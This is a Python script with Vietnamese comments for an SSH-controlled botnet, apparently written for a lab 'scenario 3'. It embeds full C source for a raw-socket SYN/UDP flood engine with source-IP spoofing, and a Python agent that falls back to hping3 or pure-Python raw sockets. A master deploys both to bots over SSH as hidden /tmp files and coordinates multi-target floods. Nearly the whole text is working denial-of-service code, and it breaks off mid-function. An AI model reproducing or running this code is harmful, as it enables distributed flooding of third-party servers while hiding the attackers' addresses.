#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
KICH BAN 3 - SSH Botnet: BotMaster + agent + SYN/UDP flood, san sang Internet.

Mo hinh (giong bao cao, lam lai cho on dinh va do duoc hieu qua):
  Master --SSH--> bot1..N (VPS/VM/IoT co sshd)
     + deploy  : day /tmp/.k3_agent.py + /tmp/.k3_syn.c, bien dich bang cc
     + attack  : moi bot chay agent nen (nohup), ghi status JSON + PID
     + status  : doc sent/elapsed/pps thuc te tung bot + tong hop
     + stop    : kill agent/hping3 sach se
     + exec / sysinfo / ping

Engine (agent tu chon neu --engine auto):
  c      : binary raw-socket C (cc -O3), ~hang tram nghin pps/bot
  hping3 : -S -p -d -i u<interval> --rand-source (dung tham so trong bao cao)
  python : raw socket thuan Python, fallback khi bot khong co cc/hping3

Multi-target: "attack a,b,c 80 10 1000" -> bot i nhan target thu i (round-robin).

Vi du:
  python3 k3_ssh_botnet.py --bots bots.json
  python3 k3_ssh_botnet.py --bots bots.json \\
      --run "ping" --run "deploy" \\
      --run "attack 203.0.113.10,203.0.113.11 80 15 5000 rand" --run "stop"
"""
# Cho phep dung type hint kieu moi (list[Bot], ...) tren moi ban Python
from __future__ import annotations

# argparse: doc tham so dong lenh (--bots, --run, --monitor...)
import argparse
# base64: ma hoa source agent/C thanh ASCII de day qua SSH
import base64
# concurrent.futures: Future de nhan ket qua lenh SSH
import concurrent.futures
# ipaddress: kiem tra chuoi source co phai IP hop le
import ipaddress
# json: doc bots.json va status JSON cua agent
import json
# os: kiem tra file, expanduser duong dan key
import os
# queue: hang doi lenh cho thread rieng cua tung bot
import queue
# shlex: quote lenh/arg an toan khi ghep chuoi shell
import shlex
# socket: resolve ten mien target (gethostbyname)
import socket
# sys: stderr/stdout, thoat chuong trinh
import sys
# threading: thread _loop cho moi bot, Lock trong Status agent
import threading
# time: sleep, do thoi gian timeout/monitor
import time

# Thu import paramiko (thu vien SSH duy nhat phai cai them)
try:
    # paramiko: SSHClient de dang nhap/exec lenh tren bot
    import paramiko
# Thieu paramiko -> bao loi ro rang va thoat ma 2
except ImportError:
    # In huong dan cai dat ra stderr
    sys.stderr.write("[-] Thieu paramiko. Cai: pip install paramiko\n")
    # Dung chuong trinh voi ma loi 2
    raise SystemExit(2)

# Phien ban script (in ra voi --version)
VERSION = "2.0"
# Duong dan agent Python tren bot (AGENT_SRC duoc day vao day)
AGENT_PATH = "/tmp/.k3_agent.py"
# Duong dan source C tren bot (C_SRC duoc day vao day)
C_PATH = "/tmp/.k3_syn.c"
# Duong dan binary C sau khi bien dich tai bot
C_BIN = "/tmp/.k3_syn"
# File JSON agent ghi tien do (sent/elapsed/running...)
STATUS_PATH = "/tmp/.k3_agent.status.json"
# File log stdout/stderr cua agent khi chay nen
LOG_PATH = "/tmp/.k3_agent.log"

# --------------------------------------------------------------------------- #
# C engine: raw socket, precomputed header, pacing theo pps, status JSON
# --------------------------------------------------------------------------- #
# Raw string: toan bo nguon C cua engine nhanh nhat, day sang bot roi cc -O3
C_SRC = r'''#define _GNU_SOURCE
// inet_pton/inet_addr: chuyen chuoi IP <-> so 32-bit
#include <arpa/inet.h>
// errno + strerror: ma loi he thong
#include <errno.h>
// sockaddr_in, htons, htonl: dia chi/port dang mang
#include <netinet/in.h>
// struct iphdr: khung header IPv4
#include <netinet/ip.h>
// struct tcphdr, TH_SYN: header TCP va co SYN
#include <netinet/tcp.h>
// struct udphdr: header UDP
#include <netinet/udp.h>
// signal/SIGTERM/SIGINT: bat tin hieu dung
#include <signal.h>
// uint32_t/uint16_t...: kieu so co do lon co dinh
#include <stdint.h>
// printf/fprintf/fopen...: in, ghi file status
#include <stdio.h>
// atoi...: chuyen chuoi thanh so
#include <stdlib.h>
// memset/strcmp/strerror: xu ly bo nho, so sanh chuoi
#include <string.h>
// socket/sendto/sockaddr: API socket
#include <sys/socket.h>
// clock_gettime/time: do thoi gian
#include <time.h>
// close/getpid/usleep: cac syscall POSIX
#include <unistd.h>

// Co chay: 1 = dang gui goi, 0 = dung (an toan trong signal handler)
static volatile sig_atomic_t g_run = 1;
// Signal handler: SIGTERM/SIGINT chi dat g_run = 0 de thoat vong lap
static void on_sig(int s) { (void)s; g_run = 0; }

// Trang thai PRNG xorshift32
static uint32_t g_seed;
// xr(): sinh 1 so ngau nhien 32-bit (xorshift32: nhanh, khong can libc)
static inline uint32_t xr(void) {
    // Nap trang thai hien tai
    uint32_t x = g_seed;
    // Ba phep xor-dich bit chuan xorshift32
    x ^= x << 13; x ^= x >> 17; x ^= x << 5;
    // Luu lai trang thai moi
    g_seed = x;
    // Tra ve so ngau nhien
    return x;
}

// now_s(): thoi gian monotonic (giay, double) - khong bi nhay khi doi gio
static double now_s(void) {
    // Bien nhan ket qua clock_gettime
    struct timespec ts;
    // CLOCK_MONOTONIC: dong ho don dieu
    clock_gettime(CLOCK_MONOTONIC, &ts);
    // Gop giay + nano giay thanh so thuc
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

// sum16(): cong 16-bit kieu one's complement tren vung nho (data, len)
static inline uint32_t sum16(const void *data, size_t len, uint32_t sum) {
    // Con tro doc tung word 16-bit
    const uint16_t *p = (const uint16_t *)data;
    // Cong cac word 16-bit, con tro tien 2 byte moi lan
    while (len > 1) { sum += *p++; len -= 2; }
    // Neu con 1 byte le -> cong not vao bit thap
    if (len) sum += *(const uint8_t *)p;
    // Tra ve tong chua gop carry
    return sum;
}

// fold(): gop carry (phan >16 bit) xuong 16 bit
static inline uint16_t fold(uint32_t sum) {
    // Lap den khi khong con carry
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    // Lay bu 1 -> checksum cuoi cung
    return (uint16_t)~sum;
}

// rand_src(): sinh IPv4 nguon ngau nhien dang so 32-bit mang
static inline uint32_t rand_src(void) {
    // Byte 0: 1..223 (tranh 0 va >223)
    return (uint32_t)(1 + xr() % 223)
         // Byte 1: 0..255
         | ((uint32_t)(xr() % 256) << 8)
         // Byte 2: 0..255
         | ((uint32_t)(xr() % 256) << 16)
         // Byte 3: 1..254 (tranh .0/.255)
         | ((uint32_t)(1 + xr() % 254) << 24);
}

// write_status(): ghi trang thai JSON ra file (atomic: ghi .tmp roi rename)
static void write_status(const char *path, unsigned long sent, double elapsed,
                         int running, int pps, const char *flood) {
    // Buffer duong dan file tam
    char tmp[256];
    // File handle
    FILE *f;
    // Tao ten file tam: <status>.tmp
    snprintf(tmp, sizeof(tmp), "%s.tmp", path);
    // Mo file tam de ghi
    f = fopen(tmp, "w");
    // Khong mo duoc thi bo qua (khong lam chet vong lap)
    if (!f) return;
    // Ghi JSON 1 dong: pid, sent, elapsed, running, engine, pps, flood
    fprintf(f, "{\"pid\":%d,\"sent\":%lu,\"elapsed\":%.2f,\"running\":%s,"
               // (tiep) - engine luon la c do binary nay chay
               "\"engine\":\"c\",\"pps\":%d,\"flood\":\"%s\"}\n",
            // (tiep) - running la true/false theo tham so
            (int)getpid(), sent, elapsed, running ? "true" : "false", pps, flood);
    // Dong file tam
    fclose(f);
    // Doi ten nguyen tu -> master khong doc phai file do dang
    rename(tmp, path);
}

// main(): diem vao cua engine C
int main(int argc, char **argv) {
    // Tham so: target, port, duration, pps, source, status, flood
    const char *target = NULL, *source = "own", *flood = "syn";
    // source = own (IP that) | rand (spoof) | IP; flood = syn | udp
    const char *status = "/tmp/.k3_agent.status.json";
    // Gia tri mac dinh + bien dem i
    int port = 80, duration = 10, pps = 500, i;
    // Dia chi dich (IP + port) cho sendto
    struct sockaddr_in dst;
    // own: IP that cua bot; src: IP nguon gui goi
    uint32_t own = 0, src;
    // Buffer goi tin: toi da 40 byte (IP+TCP), 64 cho an toan
    unsigned char pkt[64];
    // Con tro nhin vung pkt nhu header IPv4
    struct iphdr *ip = (struct iphdr *)pkt;
    // is_udp, do dai goi, so goi moi batch, fd raw socket
    int is_udp, hdr_len, batch, rawfd;
    // t0: moc bat dau; next_report: moc ghi status ke tiep
    double t0, next_report;
    // Dem tong so goi sendto thanh cong
    unsigned long sent = 0;

    // Doc argv tu 1..argc-1
    for (i = 1; i < argc; i++) {
        // --target <IP> (bat buoc)
        if (!strcmp(argv[i], "--target") && i + 1 < argc) target = argv[++i];
        // --port <so> (mac dinh 80)
        else if (!strcmp(argv[i], "--port") && i + 1 < argc) port = atoi(argv[++i]);
        // --duration <giay> (0 = vo han)
        else if (!strcmp(argv[i], "--duration") && i + 1 < argc) duration = atoi(argv[++i]);
        // --pps <so goi/giay>
        else if (!strcmp(argv[i], "--pps") && i + 1 < argc) pps = atoi(argv[++i]);
        // --source own|rand|<IP>
        else if (!strcmp(argv[i], "--source") && i + 1 < argc) source = argv[++i];
        // --status <duong dan file JSON>
        else if (!strcmp(argv[i], "--status") && i + 1 < argc) status = argv[++i];
        // --flood syn|udp
        else if (!strcmp(argv[i], "--flood") && i + 1 < argc) flood = argv[++i];
    // Dong vong lap doc tham so
    }
    // Kiem tra tham so bat buoc va hop le
    if (!target || pps < 1 || port < 1 || port > 65535) {
        // In huong dan su dung ra stderr neu tham so sai
        fprintf(stderr, "usage: %s --target IP --port N [--duration S] [--pps N] "
                        // (tiep) usage: target/port/duration/pps/source/flood
                        "[--source own|rand|IP] [--flood syn|udp] [--status F]\n", argv[0]);
        // Thoat voi ma loi 2
        return 2;
    // Dong khoi if
    }
    // flood=udp? (khac udp thi la syn)
    is_udp = !strcmp(flood, "udp");
    // Do dai goi: IP20+UDP8=28 hoac IP20+TCP20=40
    hdr_len = is_udp ? 28 : 40;

    // Xoa sach cau truc dia chi dich
    memset(&dst, 0, sizeof(dst));
    // IPv4
    dst.sin_family = AF_INET;
    // Port dich (network byte order)
    dst.sin_port = htons((uint16_t)port);
    // Doi chuoi IP target -> so 32-bit; sai -> bao loi
    if (inet_pton(AF_INET, target, &dst.sin_addr) != 1) {
        // Target khong phai IPv4 hop le
        fprintf(stderr, "bad target\n");
        // Thoat loi
        return 2;
    }

    // Tim IP that cua bot: tao socket UDP, connect() de kernel chon route
    { /* IP cua interface dung de di ra target */
        // Socket UDP tam (khong gui goi nao)
        int us = socket(AF_INET, SOCK_DGRAM, 0);
        // Neu tao duoc socket
        if (us >= 0) {
            // Bien nhan dia chi local sau connect
            struct sockaddr_in me;
            // Do dai cau truc dia chi
            socklen_t sl = sizeof(me);
            // connect UDP chi chon route ra target, khong gui goi di
            if (connect(us, (struct sockaddr *)&dst, sizeof(dst)) == 0 &&
                // getsockname(): lay IP local ma kernel da chon
                getsockname(us, (struct sockaddr *)&me, &sl) == 0)
                // Luu IP nguon that
                own = me.sin_addr.s_addr;
            // Dong socket tam
            close(us);
        }
    }
    // own: dung IP that cua bot
    if (!strcmp(source, "own")) src = own;
    // rand: src=0 -> moi goi sinh IP ngau nhien (spoof)
    else if (!strcmp(source, "rand")) src = 0; /* 0 = random moi goi */
    // Hoac mot IP nguon cu the
    else src = inet_addr(source);

    // Seed PRNG: thoi gian ^ pid ^ hang so, dam bao cac bot khac nhau
    g_seed = (uint32_t)time(NULL) ^ ((uint32_t)getpid() << 16) ^ 0x9e3779b9u;
    // seed khong duoc 0 (xorshift ket o 0)
    if (!g_seed) g_seed = 1;

    // Mo raw socket TCP hoac UDP (can root/CAP_NET_RAW)
    rawfd = socket(AF_INET, SOCK_RAW, is_udp ? IPPROTO_UDP : IPPROTO_TCP);
    // Mo that bai (thuong do khong phai root)
    if (rawfd < 0) {
        // Bao loi kem ly do
        fprintf(stderr, "raw socket: %s (can root)\n", strerror(errno));
        // Van ghi status running=false de master biet
        write_status(status, 0, 0, 0, pps, flood);
        // Thoat voi ma loi 1
        return 1;
    }
    // Bat IP_HDRINCL: tu viet header IP, kernel khong dien nua
    if (setsockopt(rawfd, IPPROTO_IP, IP_HDRINCL, &(int){1}, sizeof(int)) < 0) {
        // Bao loi setsockopt
        fprintf(stderr, "IP_HDRINCL: %s\n", strerror(errno));
        // Thoat loi
        return 1;
    }

    // Xoa sach buffer goi tin
    memset(pkt, 0, sizeof(pkt));
    // IPv4
    ip->version = 4;
    // IHL=5 -> header IP dai 5*4 = 20 byte
    ip->ihl = 5;
    // TOS=0 (khong uu tien)
    ip->tos = 0;
    // Tong do dai goi (IP + L4)
    ip->tot_len = htons((uint16_t)hdr_len);
    // Co DF (Don't Fragment)
    ip->frag_off = htons(0x4000);
    // TTL=64
    ip->ttl = 64;
    // Protocol = UDP(17) hoac TCP(6)
    ip->protocol = is_udp ? IPPROTO_UDP : IPPROTO_TCP;
    // Dia chi dich co dinh
    ip->daddr = dst.sin_addr.s_addr;

    // Nhanh UDP
    if (is_udp) {
        // Con tro toi header UDP (sau 20 byte IP)
        struct udphdr *uh = (struct udphdr *)(pkt + 20);
        // Port dich
        uh->dest = htons((uint16_t)port);
        // UDP length = 8 byte (header, khong payload)
        uh->len = htons(8);
        // IPv4 cho phep checksum UDP = 0
        uh->check = 0;
    // Nhanh TCP
    } else {
        // Con tro toi header TCP (sau 20 byte IP)
        struct tcphdr *th = (struct tcphdr *)(pkt + 20);
        // Port dich
        th->dest = htons((uint16_t)port);
        // Data offset=5 -> TCP header 20 byte
        th->doff = 5;
        // Window 64240 (gia tri pho bien)
        th->window = htons(64240);
        // Bat co SYN
        th->th_flags = TH_SYN;
    }

    // Bat SIGTERM (agent terminate) -> dung gon
    signal(SIGTERM, on_sig);
    // Bat SIGINT (Ctrl+C) -> dung gon
    signal(SIGINT, on_sig);

    // Chia pps thanh batch ~ 1/20 giay (50ms)
    batch = pps / 20;
    // Toi thieu 1 goi/lan
    if (batch < 1) batch = 1;
    // Toi da 2048 goi/lan cho pps rat cao
    if (batch > 2048) batch = 2048;

    // Moc bat dau
    t0 = now_s();
    // Lan ghi status ke tiep sau 1 giay
    next_report = t0 + 1.0;

    // Lap khi con chay va chua het duration (0 = vo han)
    while (g_run && (duration == 0 || now_s() - t0 < duration)) {
        // Bien dem vong lap batch
        int k;
        // Gui batch goi trong 1 lan
        for (k = 0; k < batch; k++) {
            // Chon IP nguon: co dinh hoac random
            uint32_t s = src ? src : rand_src();
            // Gan IP nguon vao header
            ip->saddr = s;
            // IP ID ngau nhien
            ip->id = htons((uint16_t)(xr() & 0xffff));
            // Xoa checksum cu truoc khi tinh lai
            ip->check = 0;
            // Tinh checksum header IP (20 byte)
            ip->check = fold(sum16(ip, 20, 0));

            // UDP: chi can doi source port
            if (is_udp) {
                // Lay con tro UDP header
                struct udphdr *uh = (struct udphdr *)(pkt + 20);
                // Source port ngau nhien 1024..65534
                uh->source = htons((uint16_t)(1024 + xr() % 64511));
            // TCP: doi source port, seq va tinh checksum
            } else {
                // Lay con tro TCP header
                struct tcphdr *th = (struct tcphdr *)(pkt + 20);
                // Source port ngau nhien 1024..65534
                th->source = htons((uint16_t)(1024 + xr() % 64511));
                // Seq ngau nhien 32-bit
                th->seq = htonl(xr());
                // Xoa checksum cu
                th->check = 0;
                // Khoi tinh pseudo-header: src(4) + dst(4) + 0 + proto(1) + len(2)
                {
                    // Pseudo-header 12 byte
                    struct { uint32_t s, d; uint8_t z, p; uint16_t l; } ph = {0};
                    // Bien tong checksum
                    uint32_t csum;
                    // Dien src, dst, zero
                    ph.s = s; ph.d = ip->daddr; ph.z = 0;
                    // Proto TCP, do dai TCP header=20
                    ph.p = IPPROTO_TCP; ph.l = htons(20);
                    // Cong pseudo-header
                    csum = sum16(&ph, 12, 0);
                    // Cong tiep TCP header
                    csum = sum16(th, 20, csum);
                    // Gop carry + bu 1 -> checksum TCP
                    th->check = fold(csum);
                }
            }
            // Gui goi; thanh cong thi tang bo dem
            if (sendto(rawfd, pkt, hdr_len, 0,
                       // (tiep) sendto(rawfd, pkt, hdr_len, ...)
                       (struct sockaddr *)&dst, sizeof(dst)) >= 0)
                // Dem 1 goi thanh cong
                sent++;
        }
        // Khoi pacing: tinh thoi gian ly thuyet phai troi qua
        {
            // Thoi gian can de gui sent goi o toc do pps
            double expected = (double)sent / (double)pps;
            // Thoi gian thuc da troi qua
            double actual = now_s() - t0;
            // Neu gui nhanh hon ke hoach
            if (actual < expected) {
                // Can ngu bu bao nhieu
                double d = expected - actual;
                // Gioi han ngu toi da 0.1s/lan
                if (d > 0.1) d = 0.1;
                // Ngu d micro-giay
                if (d > 0) usleep((useconds_t)(d * 1e6));
            }
        }
        // Den gio ghi status (moi ~1s)
        if (now_s() >= next_report) {
            // Ghi JSON running=true kem so goi
            write_status(status, sent, now_s() - t0, 1, pps, flood);
            // Hen lan ghi ke tiep
            next_report = now_s() + 1.0;
        }
    }

    // Dong raw socket
    close(rawfd);
    // Ghi status cuoi: running=false
    write_status(status, sent, now_s() - t0, 0, pps, flood);
    // In tong ket ra stdout (agent doc log)
    printf("done sent=%lu\n", sent);
    // Thoat thanh cong
    return 0;
}
'''

# --------------------------------------------------------------------------- #
# Python agent (fallback) - ghi cung mot status JSON
# --------------------------------------------------------------------------- #
# Raw string: toan bo agent Python duoc day sang bot roi chay nen
AGENT_SRC = r'''#!/usr/bin/env python3
# K3 bot agent: chon engine c / hping3 / python, chay nen, status JSON.
# argparse: nhan tham so tu dong lenh
import argparse
# ipaddress: (du phong) kiem tra dia chi IP
import ipaddress
# json: ghi file status JSON
import json
# os: geteuid, replace file, kiem tra duong dan...
import os
# random: sinh IP/source port/seq ngau nhien
import random
# shutil: tim hping3 trong PATH (which)
import shutil
# signal: bat SIGTERM/SIGINT
import signal
# socket: resolve target, mo raw socket
import socket
# struct: dong goi header IP/TCP thanh byte
import struct
# subprocess: chay binary C / hping3
import subprocess
# sys: stderr, exit code
import sys
# threading: Lock bao ve file status
import threading
# time: sleep, do thoi gian
import time

# Co toan cuc: agent con chay hay khong
_running = True
# Duong dan binary C tren bot
C_BIN = "/tmp/.k3_syn"
# Duong dan status JSON mac dinh
STATUS = "/tmp/.k3_agent.status.json"


# Signal handler: dat co de agent thoat vong lap
def _stop(signum, frame):
    # Khai bao dung bien toan cuc
    global _running
    # Bao cho vong lap gui goi dung lai
    _running = False


# Lop boc file status JSON, ghi an toan (atomic)
class Status:
    # Khoi tao voi cac truong ban dau (pid, target, pps...)
    def __init__(self, path, **kw):
        # Duong dan file status
        self.path = path
        # Noi dung JSON hien tai
        self.data = dict(kw)
        # Lock bao ve khi nhieu luong cung update
        self.lock = threading.Lock()
        # Ghi ngay trang thai ban dau
        self.write()

    # Cap nhat mot so truong roi ghi lai file
    def update(self, **kw):
        # Khoa de tranh ghi chen nhau
        with self.lock:
            # Gop truong moi vao du lieu
            self.data.update(kw)
            # Danh dau thoi diem cap nhat (epoch)
            self.data["updated"] = time.time()
        # Ghi ra file
        self.write()

    # Ghi JSON ra file tam roi os.replace (atomic)
    def write(self):
        # Ten file tam
        tmp = self.path + ".tmp"
        # Bat moi loi ghi file de khong lam chet agent
        try:
            # Mo file tam
            with open(tmp, "w") as fh:
                # Ghi JSON
                json.dump(self.data, fh)
            # Doi ten nguyen tu -> master khong doc phai file do
            os.replace(tmp, self.path)
        # Loi (quyen, dia day...)
        except Exception:
            # Im lang bo qua
            pass


# Chon engine gui goi theo yeu cau / tu dong
def pick_engine(requested):
    # Nguoi dung chi dinh engine cu the
    if requested and requested != "auto":
        # Dung dung engine do
        return requested
    # Co binary C va chay duoc -> uu tien C (nhanh nhat)
    if os.path.exists(C_BIN) and os.access(C_BIN, os.X_OK):
        # Chon engine C
        return "c"
    # Khong co C nhung co hping3 trong PATH
    if shutil.which("hping3"):
        # Chon hping3
        return "hping3"
    # Cuoi cung: raw socket thuan Python
    return "python"


# Chay engine C (binary .k3_syn)
def run_c(args, status):
    # Doi tham so cua agent thanh doi so cho binary C
    cmd = [C_BIN, "--target", args.target, "--port", str(args.port),
           # duration, pps
           "--duration", str(args.duration), "--pps", str(args.pps),
           # source, file status
           "--source", args.source, "--status", args.status_file,
           # kieu flood syn/udp
           "--flood", args.flood]
    # In lenh (log) de debug
    print("exec:", " ".join(cmd), flush=True)
    # Ghi status: engine c, dang chay
    status.update(engine="c", running=True, pid=os.getpid())
    # Khoi dong tien trinh C
    proc = subprocess.Popen(cmd)
    # Canh tien trinh con chay va agent con song
    while proc.poll() is None and _running:
        # Ngu 0.2s de do ton CPU
        time.sleep(0.2)
    # Neu agent bi stop ma tien trinh C van chay
    if proc.poll() is None:
        # Gui SIGTERM de no thoat gon
        proc.terminate()
        # Cho toi da 3s
        try:
            # Doi tien trinh thoat
            proc.wait(timeout=3)
        # Qua 3s chua thoat
        except subprocess.TimeoutExpired:
            # Kill tranh (SIGKILL)
            proc.kill()
    # Doc file status cuoi cung do binary C ghi
    try:
        # Mo file status
        with open(args.status_file) as fh:
            # Parse JSON
            final = json.load(fh)
        # Cap nhat sent/elapsed that tu file status
        status.update(sent=final.get("sent", 0), running=False,
                      # (tiep) va danh dau da dung
                      elapsed=final.get("elapsed", 0))
    # Khong doc duoc file status
    except Exception:
        # Van danh dau da dung
        status.update(running=False)


# Chay engine hping3 (du phong khi khong co C)
def run_hping3(args, status):
    # hping3 can quyen root
    if os.geteuid() != 0:
        # Bao loi neu khong phai root
        raise PermissionError("hping3 can root")
    # Khoang cach giua 2 goi (micro-giay) = 1e6/pps
    interval = int(1_000_000 / args.pps) if args.pps else 1000
    # -q: che output, chi in ket qua cuoi
    cmd = ["hping3", "-q"]
    # Che do UDP
    if args.flood == "udp":
        # UDP toi port dich
        cmd += ["--udp", "-p", str(args.port)]
    # Che do SYN
    else:
        # SYN, port dich, payload 0 byte
        cmd += ["-S", "-p", str(args.port), "-d", "0"]
    # -i u<us>: gui cach nhau interval micro-giay
    cmd += ["-i", "u%d" % interval]
    # source rand -> spoof ngau nhien
    if args.source == "rand":
        # Bat --rand-source
        cmd.append("--rand-source")
    # source la 1 IP cu the
    elif args.source not in ("own", ""):
        # Gia lam IP nguon do
        cmd += ["--spoof", args.source]
    # Target la tham so cuoi
    cmd.append(args.target)
    # In lenh de debug
    print("exec:", " ".join(cmd), flush=True)
    # Ghi status: engine hping3, dang chay
    status.update(engine="hping3", running=True, pid=os.getpid(), cmd=" ".join(cmd))
    # Chay hping3
    proc = subprocess.Popen(cmd)
    # Moc thoi gian
    t0 = time.monotonic()
    # So goi uoc luong
    sent = 0
    # Lan cap nhat status truoc
    last = t0
    # Lap khi agent con chay
    while _running:
        # Moi 0.5s kiem tra
        time.sleep(0.5)
        # Thoi gian da chay
        elapsed = time.monotonic() - t0
        # Het duration -> dung
        if args.duration and elapsed >= args.duration:
            # Thoat vong lap
            break
        # Uoc luong so goi = thoi gian * pps
        sent = int(elapsed * args.pps)
        # Moi ~1s ghi status 1 lan
        if time.monotonic() - last >= 1.0:
            # Cap nhat moc thoi gian
            last = time.monotonic()
            # Ghi sent/elapsed
            status.update(sent=sent, elapsed=round(elapsed, 2))
    # Dung hping3
    proc.terminate()
    # Cho hping3 thoat toi da 3s
    try:
        # Doi tien trinh thoat
        proc.wait(timeout=3)
    # Qua 3s
    except subprocess.TimeoutExpired:
        # Kill tranh
        proc.kill()
    # Ghi status cuoi: da dung, sent/elapsed
    status.update(sent=sent, running=False,
                  # (tiep)
                  elapsed=round(time.monotonic() - t0, 2))


# Tinh checksum 16-bit kieu one's complement
def csum(data):
    # Neu do dai le
    if len(data) % 2:
        # Them byte 0 cho tron cap
        data += b"\x00"
    # Tong ban dau
    total = 0
    # Duyet tung cap 2 byte
    for i in range(0, len(data), 2):
        # Gop 2 byte thanh 1 word 16-bit
        total += (data[i] << 8) + data[i + 1]
    # Gop carry lan 1
    total = (total >> 16) + (total & 0xFFFF)
    # Gop carry lan 2
    total += total >> 16
    # Bu 1, cat con 16 bit
    return (~total) & 0xFFFF


# Sinh 4 byte IP nguon ngau nhien
def rand_src_bytes():
    # Byte 0: 1..223; byte 1-2: 0..255
    return bytes((1 + random.randint(0, 222), random.randint(0, 255),
                  # Byte 3: 1..254
                  random.randint(0, 255), 1 + random.randint(0, 253)))


# Dung goi IPv4 + TCP SYN hoan chinh
def build_syn(src, dst, sport, dport, seq):
    # Data offset 5 (20 byte) + co SYN
    off = (5 << 12) | 0x002
    # TCP header ban dau (checksum=0)
    tcp = struct.pack("!HHIIHHHH", sport, dport, seq, 0, off, 64240, 0, 0)
    # Pseudo-header de tinh checksum TCP
    pseudo = src + dst + struct.pack("!BBH", 0, 6, 20)
    # Pack lai TCP header voi checksum dung
    tcp = struct.pack("!HHIIHHHH", sport, dport, seq, 0, off, 64240,
                      # (tiep)
                      csum(pseudo + tcp), 0)
    # IPv4 header ban dau (checksum=0)
    iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, random.randint(0, 65535),
                      # (tiep) flags DF, TTL 64, proto TCP(6), checksum 0
                      0x4000, 64, 6, 0, src, dst)
    # Pack lai IP header voi checksum dung
    iph = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, random.randint(0, 65535),
                      # (tiep)
                      0x4000, 64, 6, csum(iph), src, dst)
    # Goi hoan chinh = IP header + TCP header
    return iph + tcp


# Engine Python: raw socket + IP_HDRINCL, tu ghep goi SYN
def run_python(args, status):
    # Resolve target ra IPv4
    dst = socket.gethostbyname(args.target)
    # Doi IP dich sang 4 byte
    dst_b = socket.inet_aton(dst)
    # Socket UDP tam de tim IP ra ngoai
    own_s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Khoi try de luon dong socket
    try:
        # connect UDP (khong gui goi) de kernel chon route
        own_s.connect((dst, 9))
        # Lay IP local (4 byte)
        own_b = socket.inet_aton(own_s.getsockname()[0])
    # Luon dong socket tam
    finally:
        # Dong socket
        own_s.close()
    # Nguon = IP that cua bot
    if args.source == "own":
        # Co dinh IP that
        fixed = own_b
    # Nguon ngau nhien (spoof)
    elif args.source == "rand":
        # None = moi goi sinh IP ngau nhien
        fixed = None
    # Nguon la 1 IP cu the
    else:
        # Doi IP nguon sang 4 byte
        fixed = socket.inet_aton(args.source)

    # Raw socket TCP (can root)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    # Tu viet header IP
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    # Moi lan gui ~50ms goi (batch), toi da 256
    batch = max(1, min(256, int(args.pps / 20) or 1))
    # Moc bat dau
    t0 = time.monotonic()
    # Dem so goi gui thanh cong
    sent = 0
    # Lan ghi status truoc
    last = t0
    # Ghi status: engine python, IP local, dang chay
    status.update(engine="python", local_ip=socket.inet_ntoa(own_b), running=True)
    # Lap khi agent con chay
    while _running:
        # Thoi diem hien tai
        now = time.monotonic()
        # Het duration -> dung
        if args.duration and now - t0 >= args.duration:
            # Thoat vong lap
            break
        # Gui batch goi
        for _ in range(batch):
            # IP nguon co dinh hoac ngau nhien
            src = fixed if fixed else rand_src_bytes()
            # Dung goi SYN: source port ngau nhien 1024..65535
            pkt = build_syn(src, dst_b, random.randint(1024, 65535),
                            # (tiep) dport=args.port, seq ngau nhien 32-bit
                            args.port, random.randint(0, 0xFFFFFFFF))
            # Bat loi sendto
            try:
                # Gui goi toi dich
                sock.sendto(pkt, (dst, 0))
                # Thanh cong -> dem
                sent += 1
            # Loi mang tam thoi
            except OSError:
                # Bo qua, tiep tuc gui goi khac
                pass
        # Cap nhat thoi gian
        now = time.monotonic()
        # Thoi gian ly thuyet can cho sent goi
        expected = sent / float(args.pps) if args.pps else 0
        # Thoi gian thuc da troi qua
        actual = now - t0
        # Gui nhanh hon ke hoach -> ngu bu
        if actual < expected:
            # Ngu toi da 0.1s/lan
            time.sleep(min(expected - actual, 0.1))
        # Moi ~1s ghi status 1 lan
        if now - last >= 1.0:
            # Cap nhat moc
            last = now
            # Ghi sent/elapsed
            status.update(sent=sent, elapsed=round(actual, 2))
    # Dong raw socket
    sock.close()
    # Ghi status cuoi: da dung, sent/elapsed
    status.update(sent=sent, running=False,
                  # (tiep)
                  elapsed=round(time.monotonic() - t0, 2))


# Diem vao cua agent tren bot
def main():
    # Tao parser tham so
    ap = argparse.ArgumentParser()
    # Target bat buoc
    ap.add_argument("--target", required=True)
    # Port dich (mac dinh 80)
    ap.add_argument("--port", type=int, default=80)
    # Thoi gian chay giay (0 = vo han)
    ap.add_argument("--duration", type=int, default=10)
    # So goi/giay
    ap.add_argument("--pps", type=int, default=1000)
    # Nguon: own | rand | IP
    ap.add_argument("--source", default="own")
    # Kieu flood: syn | udp
    ap.add_argument("--flood", choices=["syn", "udp"], default="syn")
    # Engine: auto | c | hping3 | python
    ap.add_argument("--engine", default="auto")
    # File ghi status JSON
    ap.add_argument("--status-file", default=STATUS)
    # Co cho phep target cong khai (du phong, khong dung den)
    ap.add_argument("--allow-public", action="store_true")
    # Parse tham so dong lenh
    args = ap.parse_args()

    # Gioi han duration 0..86400 (toi da 1 ngay)
    if args.duration < 0 or args.duration > 86400:
        # Bao loi
        print("duration 0..86400", file=sys.stderr)
        # Ma loi 2
        return 2
    # Gioi han pps 1..1,
    if args.pps < 1 or args.pps > 1000000000000000000000000:
        # Bao loi
        print("pps 1..1000000", file=sys.stderr)
        # Ma loi 2
        return 2
    # Kiem tra target resolve duoc
    try:
        # Thu resolve ten mien
        socket.gethostbyname(args.target)
    # Resolve loi
    except Exception as exc:
        # Bao loi
        print("target khong hop le: %s" % exc, file=sys.stderr)
        # Ma loi 2
        return 2

    # SIGTERM -> dat _running=False
    signal.signal(signal.SIGTERM, _stop)
    # SIGINT (Ctrl+C) -> dat _running=False
    signal.signal(signal.SIGINT, _stop)

    # Chon engine theo yeu cau / tu dong
    engine = pick_engine(args.engine)
    # Tao file status voi thong tin ban dau
    status = Status(args.status_file, pid=os.getpid(), target=args.target,
                    # pid, target, port, duration
                    port=args.port, duration=args.duration, pps=args.pps,
                    # pps, source, flood, engine
                    source=args.source, flood=args.flood, engine=engine,
                    # sent=0, started=now, running=True
